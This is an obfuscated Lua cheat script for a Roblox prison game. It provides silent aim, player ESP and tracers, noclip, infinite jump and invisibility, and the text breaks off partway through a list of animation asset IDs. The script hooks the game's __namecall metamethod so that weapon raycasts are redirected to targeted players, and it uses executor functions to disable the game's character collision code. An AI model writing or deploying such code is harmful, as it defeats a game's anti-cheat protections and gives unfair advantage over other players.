local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer
while not LocalPlayer do
    Players.PlayerAdded:Wait()
    LocalPlayer = Players.LocalPlayer
end
local _a = game:GetService("Players")
local _b = _a.LocalPlayer
local _c = game:GetService("RunService")
local _d = game:GetService("UserInputService")
local _e = game:GetService("Lighting")
local _f = game:GetService("HttpService")
local _g = _a.LocalPlayer
while not _g do
	task.wait()
	_g = _a.LocalPlayer
end
local _h = _g:WaitForChild("PlayerGui")
local _i = workspace.CurrentCamera
local _j = _i.FieldOfView
local _k = _g:GetMouse()
getgenv().SilentAimSettings = {
	Enabled = true,
	ForceFieldCheck = true,
	TargetPart = "HumanoidRootPart",
	Method = "Raycast",
	VisibleCheck = true,
	TeamCheck = true,
	Smoothing = (0),
	HitChance = (100),
	FOVEnabled = true,
	FOVRadius = (100),
	FOVColor = Color3.fromRGB((255), (255), (255)),
	FOVThickness = (1),
	FriendCheck = true,
	SpinbotSpeed = (0),
	ESPEnabled = false,
	ESPNamesEnabled = true,
	ESPTargetColor = Color3.fromRGB((255), (182), (255)),
	TargetTeams = {
		Inmates = true,
		Guards = true,
		Criminals = true
	},
	HostileCheck = false,
	TrespassCheck = false,
	TracerColor = Color3.fromRGB((255), (182), (255)),
	TracerThickness = 0.1,
	TracerESPEnabled = false,
	TracerTargetOnly = false,
	Autoshoot = false,
	SilentAimRange = (500),
	CameraFOVEnabled = false,
	CameraFOV = (70),
	NoclipEnabled = false,
	InfiniteJumpEnabled = false,
	InvisibleEnabled = false,
	AntiInvisibleEnabled = false,
	TargetOnPlayer = {},
	IgnoreTargets = {},
	AimMode = "FOV",
	GunModEnabled = false,
	AutoFire = false,
	FastFirerateEnabled = false,
	FireRateValue = 0.01,
	AutoReloadEnabled = false,
	KillEffectEnabled = false,
	KillEffectColor = Color3.fromRGB((255), (255), (255)),
	KillEffectFadeDuration = 0.25,
	KillLogsEnabled = false,
	HitLogsEnabled = false,
	HitboxExpanderEnabled = false,
	HitboxTeamCheck = true,
	GetWeaponsList = {},
	AutoGetWeapons = false,
	InfiniteStamina = false,
	WalkSpeedEnabled = false,
	WalkSpeed = (16),
	HitboxSize = (1),
	HitboxTransparency = 0.5,
	HitboxShape = "Box",
	GunSwitchList = {},
	GunSwitchDelay = 0.01,
	GunSwitchEnabled = false,
	GunSwitchCycleAll = false,
	ESPTextColor = Color3.fromRGB((255), (255), (255)),
	ESPTargetTextColor = Color3.fromRGB((255), (182), (255)),
	ESPTargetNameEnabled = false,
	TargetCustomText = "Target",
	ESPNameTextSize = (12),
	ESPTargetNameTextSize = (12),
}
local _l = getgenv().SilentAimSettings
local _m = nil
local _n = nil
local _o = nil
local _p = nil
local _q = nil
local _r = Instance.new("ScreenGui")
_r.Name = "FOVGui"
_r.ResetOnSpawn = false
_r.Parent = _h
local _s = Instance.new("Frame", _r)
_s.Size = UDim2.new((0), _l.FOVRadius * (2), (0), _l.FOVRadius * (2))
_s.AnchorPoint = Vector2.new(0.5, 0.5)
_s.Position = UDim2.new(0.5, (0), 0.5, (0))
_s.BackgroundColor3 = Color3.fromRGB((0), (0), (0))
_s.BackgroundTransparency = (1)
_s.BorderSizePixel = (0)
Instance.new("UICorner", _s).CornerRadius = UDim.new((1), (0))
Instance.new("UIStroke", _s).Color = _l.FOVColor
_s.UIStroke.Thickness = _l.FOVThickness
_s.Visible = _l.Enabled and _l.FOVEnabled
function toggleFOVCircle(_t)
	local _u = _s:FindFirstChild("UIStroke")
	if _u then
		_u.Enabled = not _t
	end
end
function toggleForceFieldCheck(_v)
	_l.ForceFieldCheck = _v
end
local _w = {}
local function _x(_y)
	local _z = _w[_y]
	if _z then
		if _z.Beam then
			_z.Beam:Destroy()
		end
		if _z.Start then
			_z.Start:Destroy()
		end
		if _z.End then
			_z.End:Destroy()
		end
		_w[_y] = nil
	end
end
local function _A()
	for _B, _C in pairs(_w) do
		_x(_B)
	end
end
local function _D(_E)
	if _o and _o.Parent and _E.Character and _o.Parent == _E.Character then
		return _l.TracerColor
	end
	if _E.TeamColor then
		return _E.TeamColor.Color
	elseif _E.Team and _E.Team.TeamColor then
		return _E.Team.TeamColor.Color
	end
	return _l.TracerColor
end
local function _F(_G)
	local _H = _G.Character
	local _I = _g.Character
	local _J = _I and _I:FindFirstChild("HumanoidRootPart")
	local _K = _H and _H:FindFirstChild("HumanoidRootPart")
	if not _H or not _J or not _K then
		_x(_G)
		return
	end
	local _L = _w[_G]
	if _L then
		if _L.Start.Parent ~= _J or _L.End.Parent ~= _K then
			_x(_G)
			_L = nil
		end
	end
	if not _L then
		local _M = Instance.new("Attachment")
		_M.Parent = _J
		local _N = Instance.new("Attachment")
		_N.Parent = _K
		local _O = Instance.new("Beam")
		_O.Name = "TracerBeam"
		_O.Attachment0 = _M
		_O.Attachment1 = _N
		_O.FaceCamera = true
		_O.Parent = _K
		_L = {
			Beam = _O,
			Start = _M,
			End = _N
		}
		_w[_G] = _L
	end
	local _P = _D(_G)
	_L.Beam.Color = ColorSequence.new(_P)
	_L.Beam.Width0 = _l.TracerThickness
	_L.Beam.Width1 = _l.TracerThickness
	_L.Beam.Enabled = true
end
local function _Q()
	if _l.Enabled and _o and _o.Parent then
		local _R = _o.Parent
		if _R:IsA("Model") then
			return _a:GetPlayerFromCharacter(_R)
		end
	end
	return nil
end
local function _S()
	if not _l.ESPEnabled or not _l.TracerESPEnabled then
		_A()
		return
	end
	if _l.TracerTargetOnly then
		local _T = _Q()
		for _U, _V in ipairs(_a:GetPlayers()) do
			if _V ~= _g then
				if _V == _T then
					local _W = _V.Character
					local _X = _W and _W:FindFirstChildOfClass("Humanoid")
					if _W and _X and _X.Health > (0) then
						_F(_V)
					else
						_x(_V)
					end
				else
					_x(_V)
				end
			end
		end
		return
	end
	for _Y, _Z in ipairs(_a:GetPlayers()) do
		if _Z ~= _g then
			local _ba = _Z.Character
			local _bb = _ba and _ba:FindFirstChildOfClass("Humanoid")
			if _ba and _bb and _bb.Health > (0) then
				_F(_Z)
			else
				_x(_Z)
			end
		end
	end
	for _bc, _bd in pairs(_w) do
		if not _bc.Parent or _bc == _g then
			_x(_bc)
		end
	end
end
local _be = game:GetService("GuiService")
local function _bf()
	local _bg = _d:GetMouseLocation()
	local _bh = _be:GetGuiInset()
	return Vector2.new(_bg.X - _bh.X, _bg.Y - _bh.Y)
end
local function _bi()
	if not _s then
		return
	end
	_s.AnchorPoint = Vector2.new(0.5, 0.5)
	local _bj = _d:GetLastInputType() == Enum.UserInputType.Touch
	if _bj then
		_s.Position = UDim2.new(0.5, (0), 0.5, (0))
	else
		local _bk = _bf()
		_s.Position = UDim2.new((0), _bk.X, (0), _bk.Y)
	end
end
local function _bl(_bm)
	if not _bm then
		return false
	end
	local _bn = _bm:FindFirstChild("HumanoidRootPart")
	if not _bn then
		return false
	end
	local _bo = _g.Character
	local _bp = _bo and _bo:FindFirstChild("HumanoidRootPart")
	if not _bp then
		return false
	end
	local _bq = _bn.Position
	local _br = _bp.Position - _bq
	local _bs = RaycastParams.new()
	_bs.FilterType = Enum.RaycastFilterType.Blacklist
	_bs.FilterDescendantsInstances = {
		_g.Character,
		_bm
	}
	local _bt = workspace:Raycast(_bq, _br, _bs)
	return _bt == nil
end
local function _bu(_bv)
	if not _bv or _bv == _g then
		return false
	end
	if not _bv.Character then
		return false
	end
	if _l.IgnoreTargets and #_l.IgnoreTargets > (0) then
		for _bw, _bx in ipairs(_l.IgnoreTargets) do
			if _bv.Name == _bx then
				return false
			end
		end
	end
	local _by = _bv.Character:FindFirstChildOfClass("Humanoid")
	local _bz = _bv.Character:FindFirstChild("HumanoidRootPart")
	if not _by or _by.Health <= (0) or not _bz then
		return false
	end
	if _l.FriendCheck and _g:IsFriendsWith(_bv.UserId) then
		return false
	end
	if _l.TeamCheck then
		if _g.Team and _bv.Team == _g.Team then
			return false
		end
	end
	if _bv.Team and _l.TargetTeams and not _l.TargetTeams[_bv.Team.Name] then
		return false
	end
	if _l.SilentAimRange then
		local _bA = _g.Character and _g.Character:FindFirstChild("HumanoidRootPart")
		if _bA then
			local _bB = (_bz.Position - _bA.Position).Magnitude
			if _bB > _l.SilentAimRange then
				return false
			end
		end
	end
	if _l.VisibleCheck then
		if not _bl(_bv.Character) then
			return false
		end
	end
	if _l.ForceFieldCheck then
		if _bv.Character:FindFirstChildOfClass("ForceField") then
			return false
		end
	end
	if _l.HostileCheck or _l.TrespassCheck then
		local _bC = _g.Team and _g.Team.Name
		local _bD = _bv.Team and _bv.Team.Name
		local _bE = (_bC == "Guards" or _bC == "Criminals")
		local _bF = (_bD == "Inmates")
		if _bE and _bF then
			local _bG = _bv.Character:GetAttribute("Hostile")
			local _bH = _bv.Character:GetAttribute("Trespassing")
			if _l.HostileCheck and _l.TrespassCheck then
				if not _bG and not _bH then
					return false
				end
			elseif _l.HostileCheck then
				if not _bG then
					return false
				end
			elseif _l.TrespassCheck then
				if not _bH then
					return false
				end
			end
		end
	end
	return true
end
local _bI = {
	"Head",
	"Torso",
	"Left Arm",
	"Right Arm",
	"Left Leg",
	"Right Leg",
	"HumanoidRootPart"
}
local _bJ = "HumanoidRootPart"
task.spawn(function()
	while true do
		if _l.TargetPart == "Random" then
			_bJ = _bI[math.random((1), #_bI)]
		end
		task.wait(0.5)
	end
end)
local function _bK()
	if _l.TargetPart == "Random" then
		return _bJ
	end
	return _l.TargetPart
end
local function _bL()
	if _l.TargetOnPlayer and #_l.TargetOnPlayer > (0) then
		local _bM = nil
		local _bN = math.huge
		for _bO, _bP in ipairs(_l.TargetOnPlayer) do
			local _bQ = _a:FindFirstChild(_bP)
			if _bQ and _bu(_bQ) then
				local _bR = _bQ.Character:FindFirstChild(_bK()) or _bQ.Character:FindFirstChild("HumanoidRootPart")
				if _bR then
					local _bS, _bT = _i:WorldToViewportPoint(_bR.Position)
					if _bT then
						local _bU = Vector2.new(_i.ViewportSize.X / (2), _i.ViewportSize.Y / (2))
						local _bV = _bf()
						local _bW = not _d.TouchEnabled
						local _bX
						if _bW then
							_bX = (Vector2.new(_bS.X, _bS.Y) - Vector2.new(_bV.X, _bV.Y)).Magnitude
						else
							_bX = (Vector2.new(_bS.X, _bS.Y) - _bU).Magnitude
						end
						if _bX < _bN then
							_bM = _bR
							_bN = _bX
						end
					end
				end
			end
		end
		if _bM then
			return _bM
		end
		return nil
	end
	local _bY = _g.Character and _g.Character:FindFirstChild("HumanoidRootPart")
	if not _bY then
		return nil
	end
	local _bZ = Vector2.new(_i.ViewportSize.X / (2), _i.ViewportSize.Y / (2))
	local _ca = _bf()
	local _cb = not _d.TouchEnabled
	local _cc = nil
	local _cd = math.huge
	if _l.AimMode == "Distance" then
		for _ce, _cf in ipairs(_a:GetPlayers()) do
			if _bu(_cf) then
				local _cg = _cf.Character:FindFirstChild(_bK()) or _cf.Character:FindFirstChild("HumanoidRootPart")
				if _cg then
					local _ch = (_cg.Position - _bY.Position).Magnitude
					if _ch < _cd then
						_cc = _cg
						_cd = _ch
					end
				end
			end
		end
		return _cc
	end
	for _ci, _cj in ipairs(_a:GetPlayers()) do
		if _bu(_cj) then
			local _ck = _cj.Character:FindFirstChild(_bK()) or _cj.Character:FindFirstChild("HumanoidRootPart")
			if _ck then
				local _cl, _cm = _i:WorldToViewportPoint(_ck.Position)
				if _cm then
					local _cn
					if _cb then
						_cn = (Vector2.new(_cl.X, _cl.Y) - Vector2.new(_ca.X, _ca.Y)).Magnitude
					else
						_cn = (Vector2.new(_cl.X, _cl.Y) - _bZ).Magnitude
					end
					if _cn <= _l.FOVRadius then
						local _co = (_ck.Position - _bY.Position).Magnitude
						if _co < _cd then
							_cc = _ck
							_cd = _co
						end
					end
				end
			end
		end
	end
	return _cc
end
local _cp = {
	FindPartOnRayWithIgnoreList = {
		ArgCountRequired = (3),
		Args = {
			"Instance",
			"Ray",
			"table",
			"boolean",
			"boolean"
		}
	},
	FindPartOnRayWithWhitelist = {
		ArgCountRequired = (3),
		Args = {
			"Instance",
			"Ray",
			"table",
			"boolean"
		}
	},
	FindPartOnRay = {
		ArgCountRequired = (2),
		Args = {
			"Instance",
			"Ray",
			"Instance",
			"boolean",
			"boolean"
		}
	},
	Raycast = {
		ArgCountRequired = (3),
		Args = {
			"Instance",
			"Vector3",
			"Vector3",
			"RaycastParams"
		}
	}
}
local function _cq(_cr)
	_cr = math.floor(_cr)
	local _cs = math.floor(Random.new().NextNumber(Random.new(), (0), (1)) * (100)) / (100)
	return _cs <= _cr / (100)
end
local function _ct(_cu, _cv)
	local _cw = (0)
	if #_cu < _cv.ArgCountRequired then
		return false
	end
	for _cx, _cy in next, _cu do
		if typeof(_cy) == _cv.Args[_cx] then
			_cw = _cw + (1)
		end
	end
	return _cw >= _cv.ArgCountRequired
end
local function _cz(_cA, _cB, _cC)
	if typeof(_cC) ~= "Instance" or not _cC.Parent then
		return _cB
	end
	local _cD = _cB.Magnitude
	if _cD == (0) then
		_cD = (1000)
	end
	local _cE = _cC.Size
	local _cF = (math.random() - 0.5) * (_cE.X + (2)) * 0.2
	local _cG = (math.random() - 0.5) * (_cE.Y + (2)) * 0.2
	local _cH = (math.random() - 0.5) * (_cE.Z + (2)) * 0.2
	local _cI = Vector3.new(_cF, _cG, _cH)
	if _cI.Magnitude == (0) then
		_cI = Vector3.new(0.1, 0.1, 0.1)
	end
	local _cJ = _n or _cC.Position
	local _cK = _cJ + _cI
	local _cL = (_cK - _cA)
	local _cM = _cL.Magnitude
	if _cM == (0) then
		return _cB
	end
	local _cN = math.max(_cD, _cM)
	return _cL.Unit * _cN
end
local function _cO(_cP, _cQ)
	if _o and _o.Parent then
		return _cz(_cP, _cQ, _o)
	end
	return nil
end
local function _cR(_cS)
	if not _cS then
		return
	end
	local _cT
	if typeof(_cS) == "Instance" then
		_cT = _cS
	elseif typeof(_cS) == "table" and _cS.Instance then
		_cT = _cS.Instance
	end
	if not _cT or not _cT:IsA("BasePart") then
		return
	end
	local _cU = _cT:FindFirstAncestorOfClass("Model")
	if not _cU then
		return
	end
	local _cV = _a:GetPlayerFromCharacter(_cU)
	if not _cV or _cV == _g then
		return
	end
	if _l.HitLogsEnabled then
		Library:Notify({
			Title = "Hit Logs",
			Description = "You hit " .. _cV.Name,
			Time = (3),
		})
	end
	playHitSound()
end
local function _cW(_cX, _cY, _cZ, _da)
	local _db = _g.Character
	if not _db then
		return false
	end
	local _dc = _da and _da.Magnitude or (0)
	if _cZ and (_cZ - _i.CFrame.Position).Magnitude <= (2) then
		if _dc < (30) then
			return false
		end
	end
	local _dd = nil
	if _cY == "Raycast" then
		local _de = _cX[(4)]
		if typeof(_de) == "RaycastParams" then
			_dd = _de.FilterDescendantsInstances
		end
	elseif _cY == "FindPartOnRayWithIgnoreList" then
		if typeof(_cX[(3)]) == "table" then
			_dd = _cX[(3)]
		end
	elseif _cY == "FindPartOnRay" or _cY == "findPartOnRay" then
		if typeof(_cX[(3)]) == "table" then
			_dd = _cX[(3)]
		elseif typeof(_cX[(4)]) == "table" then
			_dd = _cX[(4)]
		end
	end
	if _dd then
		for _df, _dg in next, _dd do
			if _dg == _db then
				return true
			end
		end
	end
	if _cZ and (_cZ - _i.CFrame.Position).Magnitude <= (2) then
		return true
	end
	return false
end
local function _dh(_di, _dj)
	if _di == "FindPartOnRayWithIgnoreList" or _di == "FindPartOnRayWithWhitelist" or _di == "FindPartOnRay" or _di == "findPartOnRay" then
		local _dk = _dj[(2)]
		if typeof(_dk) == "Ray" then
			return _dk.Origin, _dk.Direction
		end
	elseif _di == "Raycast" then
		local _dl = _dj[(2)]
		local _dm = _dj[(3)]
		if typeof(_dl) == "Vector3" and typeof(_dm) == "Vector3" then
			return _dl, _dm
		end
	end
	return nil, nil
end
local _dn
_dn = hookmetamethod(game, "__namecall", newcclosure(function(...)
	local _do = getnamecallmethod()
	local _dp = {
		...
	}
	local _dq = _dp[(1)]
	if _do == "Play" and _dq.ClassName == "Sound" and not checkcaller() then
		local _dr = _dq.Parent and _dq.Parent.Parent
		local _ds = _g.Character
		if _ds and _dr and _dr.Parent == _ds and _dr.ClassName == "Tool" and _dr:GetAttribute("ToolType") == "Gun" then
			local _dt = _dq:Clone()
			_dt.Parent = _i
			_dt.Playing = true
			task.delay((5), _dt.Destroy, _dt)
			return
		end
	end
	if _q and _dq == _q and _do == "FireServer" then
		local _du = _dp[(2)]
		local _dv = type(_du) == "table" and _du[(1)] or nil
		local _dw = _dv and _dv[(3)] or nil
		task.defer(function()
			local _dx, _dy = pcall(function()
				return _dw and typeof(_dw) == "Instance" and _dw.Parent and _dw.Name ~= "" and _dw
			end)
			if _dx and _dy then
				_cR(_dy)
			end
		end)
	end
	if _dq == workspace and not checkcaller() then
		local _dz, _dA = _dh(_do, _dp)
		if _dz and _dA and _cW(_dp, _do, _dz, _dA) then
			if _l.Enabled and _l.Method:lower() == _do:lower() and not AutoShootRaycastInProgress then
				local _dB = _cq(_l.HitChance)
				if _dB == true then
					if _do == "FindPartOnRayWithIgnoreList" and _ct(_dp, _cp.FindPartOnRayWithIgnoreList) then
						local _dC = _cO(_dz, _dA)
						if _dC then
							_dp[(2)] = Ray.new(_dz, _dC)
						end
					elseif _do == "FindPartOnRayWithWhitelist" and _ct(_dp, _cp.FindPartOnRayWithWhitelist) then
						local _dD = _cO(_dz, _dA)
						if _dD then
							_dp[(2)] = Ray.new(_dz, _dD)
						end
					elseif (_do == "FindPartOnRay" or _do == "findPartOnRay") and _ct(_dp, _cp.FindPartOnRay) then
						local _dE = _cO(_dz, _dA)
						if _dE then
							_dp[(2)] = Ray.new(_dz, _dE)
						end
					elseif _do == "Raycast" and _ct(_dp, _cp.Raycast) then
						local _dF = _cO(_dz, _dA)
						if _dF then
							_dp[(3)] = _dF
						end
					end
				end
			end
			local _dG = table.pack(_dn(unpack(_dp)))
			return table.unpack(_dG, (1), _dG.n)
		end
	end
	return _dn(...)
end))
task.spawn(function()
	while task.wait(0.1) do
		if _l.Enabled then
			_o = _bL()
		else
			_o = nil
		end
	end
end)
local _dH = 1.5
_c.RenderStepped:Connect(function(_dI)
	if workspace.CurrentCamera then
		if _l.CameraFOVEnabled and _l.CameraFOV then
			workspace.CurrentCamera.FieldOfView = _l.CameraFOV
		else
			workspace.CurrentCamera.FieldOfView = _j
		end
	end
	_bi()
	if _s then
		_s.Visible = _l.Enabled and _l.FOVEnabled
		_s.Size = UDim2.new((0), _l.FOVRadius * (2), (0), _l.FOVRadius * (2))
		if _s:FindFirstChild("UIStroke") then
			_s.UIStroke.Thickness = _l.FOVThickness
		end
	end
	if _l.Enabled and _o and _o.Parent then
		if not _n then
			_n = _o.Position
		else
			local _dJ = _l.Smoothing * _dH
			local _dK = (1)
			if _dJ > 0.0001 then
				_dK = (1) - math.exp(-_dI / _dJ)
			end
			_n = _n:Lerp(_o.Position, _dK)
		end
	else
		_n = nil
	end
	_S()
end)
local function _dL()
	for _dM, _dN in ipairs(_a:GetPlayers()) do
		if _dN ~= _g and _dN.Character then
			local _dO = _dN.Character:FindFirstChild("ESPHighlight")
			if _dO and _dO:IsA("Highlight") then
				local _dP = Color3.fromRGB((255), (0), (0))
				if _dN.TeamColor then
					_dP = _dN.TeamColor.Color
				elseif _dN.Team and _dN.Team.TeamColor then
					_dP = _dN.Team.TeamColor.Color
				end
				_dO.FillColor = _dP
				_dO.OutlineColor = _dP
				_dO.FillTransparency = 0.85
				_dO.OutlineTransparency = (0)
			end
			local _dQ = _dN.Character:FindFirstChild("Head")
			if _dQ then
				local _dR = _dQ:FindFirstChild("ESPNameTag")
				if _dR then
					local _dS = _dR:FindFirstChild("NameLabel") or _dR:FindFirstChildOfClass("TextLabel")
					if _dS then
						_dS.TextColor3 = _l.ESPTextColor or Color3.fromRGB((255), (255), (255))
						_dS.TextSize = _l.ESPNameTextSize or (12)
						_dS.TextStrokeColor3 = Color3.fromRGB((0), (0), (0))
					end
				end
			end
		end
	end
end
local function _dT(_dU)
	if not _dU or not _dU.Character then
		return
	end
	local _dV = _l.ESPTargetColor or Color3.fromRGB((255), (182), (255))
	local _dW = _dU.Character:FindFirstChild("ESPHighlight")
	if _dW and _dW:IsA("Highlight") then
		_dW.FillColor = _dV
		_dW.OutlineColor = _dV
		_dW.FillTransparency = 0.65
		_dW.OutlineTransparency = (0)
	end
end
local function _dX(_dY)
	local _dZ = _dY:FindFirstChild("ESPTargetNameTag")
	if not _dZ then
		_dZ = Instance.new("BillboardGui")
		_dZ.Name = "ESPTargetNameTag"
		_dZ.Size = UDim2.new((0), (200), (0), (30))
		_dZ.StudsOffset = Vector3.new((0), 1.5, (0))
		_dZ.AlwaysOnTop = true
		_dZ.Parent = _dY
		local _ea = Instance.new("TextLabel")
		_ea.Name = "TargetLabel"
		_ea.BackgroundTransparency = (1)
		_ea.Size = UDim2.new((1), (0), (1), (0))
		_ea.Text = _l.TargetCustomText or "Target"
		_ea.Font = Enum.Font.GothamBold
		_ea.TextStrokeTransparency = (0)
		_ea.TextStrokeColor3 = Color3.fromRGB((0), (0), (0))
		_ea.Parent = _dZ
	end
	return _dZ
end
local function _eb(_ec)
	if _p and _p ~= _ec and _p.Character then
		local _ed = _p.Character:FindFirstChild("Head")
		if _ed then
			local _ee = _ed:FindFirstChild("ESPTargetNameTag")
			if _ee then
				_ee:Destroy()
			end
		end
	end
	if not _ec or not _ec.Character then
		return
	end
	local _ef = _ec.Character:FindFirstChild("Head")
	if not _ef then
		return
	end
	if _l.ESPTargetNameEnabled then
		local _eg = _dX(_ef)
		local _eh = _eg:FindFirstChild("TargetLabel")
		if _eh then
			_eh.TextColor3 = _l.ESPTargetTextColor or Color3.fromRGB((255), (182), (255))
			_eh.TextSize = _l.ESPTargetNameTextSize or (12)
			_eh.Text = _l.TargetCustomText or "Target"
		end
	else
		local _ei = _ef:FindFirstChild("ESPTargetNameTag")
		if _ei then
			_ei:Destroy()
		end
	end
end
getgenv().SetTargetCustomText = function(_ej)
	if not _ej or _ej == "" then
		_ej = "Target"
	end
	_l.TargetCustomText = _ej
	for _ek, _el in ipairs(_a:GetPlayers()) do
		if _el.Character then
			local _em = _el.Character:FindFirstChild("Head")
			if _em then
				local _en = _em:FindFirstChild("ESPTargetNameTag")
				if _en then
					local _eo = _en:FindFirstChild("TargetLabel")
					if _eo then
						_eo.Text = _ej
					end
				end
			end
		end
	end
end
local function _ep()
	if not _l.ESPEnabled then
		return
	end
	_dL()
	local _eq = _Q()
	if _eq and _eq.Character then
		_dT(_eq)
	end
	_eb(_eq)
	_p = _eq
end
_c.RenderStepped:Connect(function()
	if _l.ESPEnabled then
		_ep()
	end
end)
task.spawn(function()
	while task.wait(0.5) do
		if _l.ESPEnabled then
			for _er, _es in ipairs(_a:GetPlayers()) do
				if _es ~= _g and _es.Character then
					local _et = _es.Character:FindFirstChildOfClass("Humanoid")
					if _et and _et.Health > (0) then
						applyESP(_es)
					else
						removeESP(_es)
					end
				end
			end
		end
	end
end)
_c.RenderStepped:Connect(function()
	if _l.SpinbotSpeed > (0) then
		local _eu = _g.Character
		local _ev = _eu and _eu:FindFirstChild("HumanoidRootPart")
		if _ev then
			_ev.CFrame = _ev.CFrame * CFrame.Angles((0), math.rad(_l.SpinbotSpeed), (0))
		end
	end
end)
pcall(function()
	local _ew = newcclosure(function()
	end)
	for _ex, _ey in next, getgc(false) do
		if typeof(_ey) == "function" then
			local _ez, _eA = pcall(debug.info, _ey, "s")
			if _ez and _eA and _eA:find("CharacterCollision") then
				pcall(hookfunction, _ey, _ew)
			end
		end
	end
end)
local _eB = nil
local function _eC()
	local _eD = _g.Character
	if not _eD then
		return
	end
	for _eE, _eF in ipairs(_eD:GetDescendants()) do
		if _eF:IsA("BasePart") and _eF.CanCollide then
			_eF.CanCollide = false
		end
	end
end
local function _eG()
	if _eB then
		return
	end
	_eB = _c.Stepped:Connect(_eC)
end
local function _eH()
	if _eB then
		_eB:Disconnect()
		_eB = nil
	end
end
getgenv().SetNoclipEnabled = function(_eI)
	_l.NoclipEnabled = _eI == true
	if _l.NoclipEnabled then
		_eG()
	else
		_eH()
	end
end
_d.JumpRequest:Connect(function()
	if _l.InfiniteJumpEnabled then
		local _eJ = _g.Character
		local _eK = _eJ and _eJ:FindFirstChildOfClass("Humanoid")
		if _eK then
			_eK:ChangeState(Enum.HumanoidStateType.Jumping)
		end
	end
end)
getgenv().SetInfiniteJumpEnabled = function(_eL)
	_l.InfiniteJumpEnabled = _eL == true
end
local _eM = nil
local _eN = nil
local _eO = "InvisibleRender"
local _eP = {}
local _eQ = {}
local function _eR(_eS)
	local _eT = _eS:FindFirstChildOfClass("Humanoid")
	if not _eT then
		return nil
	end
	local _eU = _eT:FindFirstChildOfClass("Animator")
	if not _eU then
		return nil
	end
	local _eV = _eT.RigType == Enum.HumanoidRigType.R15
	local _eW = Instance.new("Animation")
	_eW.AnimationId = _eV and "rbxassetid://18665825805" or "rbxassetid://215384594"
	local _eX = _eU:LoadAnimation(_eW)
	_eX.Priority = Enum.AnimationPriority.Action4
	_eX:Play((0), 0.001, (0))
	_eW:Destroy()
	task.delay((0), function()
		_eX.TimePosition = _eV and 1.95 or 0.4
	end)
	return _eX
end
local function _eY()
	pcall(function()
		_c:UnbindFromRenderStep(_eO)
	end)
	if _eN then
		_eN:Stop()
		_eN:Destroy()
		_eN = nil
	end
	local _eZ = _g.Character
	local _fa = _eZ and _eZ:FindFirstChild("HumanoidRootPart")
	if _fa and _eM then
		_fa.CFrame = _eM
		local _fb = _fa.AssemblyLinearVelocity
		_fa.AssemblyLinearVelocity = Vector3.new(_fb.X, (0), _fb.Z)
	end
	_eM = nil
	if _eZ then
		for _fc, _fd in ipairs(_eZ:GetDescendants()) do
			if _fd:IsA("BasePart") and _fd ~= _fa then
				if _eP[_fd] ~= nil then
					_fd.Transparency = _eP[_fd]
				end
				if _eQ[_fd] ~= nil then
					_fd.CanCollide = _eQ[_fd]
				end
			end
		end
		if _fa then
			_fa.Transparency = (1)
		end
	end
	table.clear(_eP)
	table.clear(_eQ)
end
local function _fe()
	local _ff = _g.Character
	if not _ff then
		return
	end
	local _fg = _ff:FindFirstChildOfClass("Humanoid")
	local _fh = _ff:FindFirstChild("HumanoidRootPart")
	if not _fg or not _fh then
		return
	end
	_eN = _eR(_ff)
	_eM = nil
	table.clear(_eP)
	table.clear(_eQ)
	for _fi, _fj in ipairs(_ff:GetDescendants()) do
		if _fj:IsA("BasePart") and _fj ~= _fh then
			_eP[_fj] = _fj.Transparency
			_eQ[_fj] = _fj.CanCollide
			_fj.Transparency = 0.5
			_fj.CanCollide = false
		end
	end
	_fh.Transparency = (1)
	pcall(function()
		_c:UnbindFromRenderStep(_eO)
	end)
	_c:BindToRenderStep(_eO, Enum.RenderPriority.Camera.Value - (1), function()
		if _l.InvisibleEnabled and _eM and _fh.Parent then
			_fh.CFrame = _eM
			if _eN then
				_eN:AdjustWeight(0.001)
			end
		end
	end)
end
_c.Heartbeat:Connect(function()
	if not _l.InvisibleEnabled then
		return
	end
	local _fk = _g.Character
	local _fl = _fk and _fk:FindFirstChildOfClass("Humanoid")
	local _fm = _fk and _fk:FindFirstChild("HumanoidRootPart")
	if not _fl or not _fm then
		return
	end
	local _fn = _fl.RigType == Enum.HumanoidRigType.R15
	local _fo = _fl.HipHeight + (_fm.Size.Y / (2)) - (1)
	_eM = _fm.CFrame
	_fm.CFrame = (_fm.CFrame - Vector3.new((0), _fo, (0))) * CFrame.Angles(math.rad(_fn and (180) or (90)), (0), (0))
	local _fp = _fm.AssemblyLinearVelocity
	_fm.AssemblyLinearVelocity = Vector3.new(_fp.X, (0), _fp.Z)
	if _eN then
		_eN:AdjustWeight((100))
	end
end)
_g.CharacterAdded:Connect(function(_fq)
	if _l.InvisibleEnabled then
		task.wait(0.5)
		_fe()
	end
end)
getgenv().SetInvisibleEnabled = function(_fr)
	_l.InvisibleEnabled = _fr == true
	if _l.InvisibleEnabled then
		_fe()
	else
		_eY()
	end
end
local _fs = {}
local _ft = {}
local _fu = {
	["http://www.roblox.com/asset/?id=125750702"] = true,
	["http://www.roblox.com/asset/?id=128777973"] = true,
	["http://www.roblox.com/asset/?id=128853357"] = true,
	["http://www.roblox.com/asset/?id=129423030"] = true,
	["http://www.roblox.com/asset/?id=129423131"] = true,
	["http://www.roblox.com/asset/?id=129967390"] = true,
	["http://www.roblox.com/asset/?id=129967478"] = true,
	["http://www.roblox.com/asset/?id=178130996"] = true,
	["http://www.roblox.com/asset/?id=180426354"] = true,
	["http://www.roblox.com/asset/?id=180435571"] = true,
	["http://www.roblox.com/asset/?id=180435792"] = true,
	["http://www.roblox.com/asset/?id=180436148"] = true,
	["http://www.roblox.com/asset/?id=180436334"] = true,
	["http://www.roblox.com/asset/?id=182393478"] = true,
	["http://www.roblox.com/asset/?id=182435998"] = true,
	["http://www.roblox.com/asset/?id=182436842"] = true,
	["http://www.roblox.com/asset/?id=182436935"] = true,
	["http://www.roblox.com/asset/?id=182491037"] = true,
	["http://www.roblox.com/asset/?id=182491065"] = true,
	["http://www.roblox.com/asset/?id=182491248"] = true,
	["http://www.roblox.com/asset/?id=182491277"] = true,
	["http://www.roblox.com/asset/?id=182491368"] = true,
	["http://www.roblox.com/asset/?id=182491423"] = true,
	["rbxassetid://279227693"] = true,
	["rbxassetid://279229192"] = true,
	["rbxassetid://287112271"] = true,
	["rbxassetid://388723916"] = true,
	["rbxassetid://388726667"] = true,
	["rbxassetid://389472570"] = true,
	["rbxassetid://405194080"] = true,
	["rbxassetid://405212265"] = true,
	["rbxassetid://481088553"] = true,
	["rbxassetid://481089053"] = true,
	["rbxassetid://484200742"] = true,
	["rbxassetid://484926359"] = true,
	["rbxassetid://83690472549256"] = true,
	["rbxassetid://107176344504758"] = true,
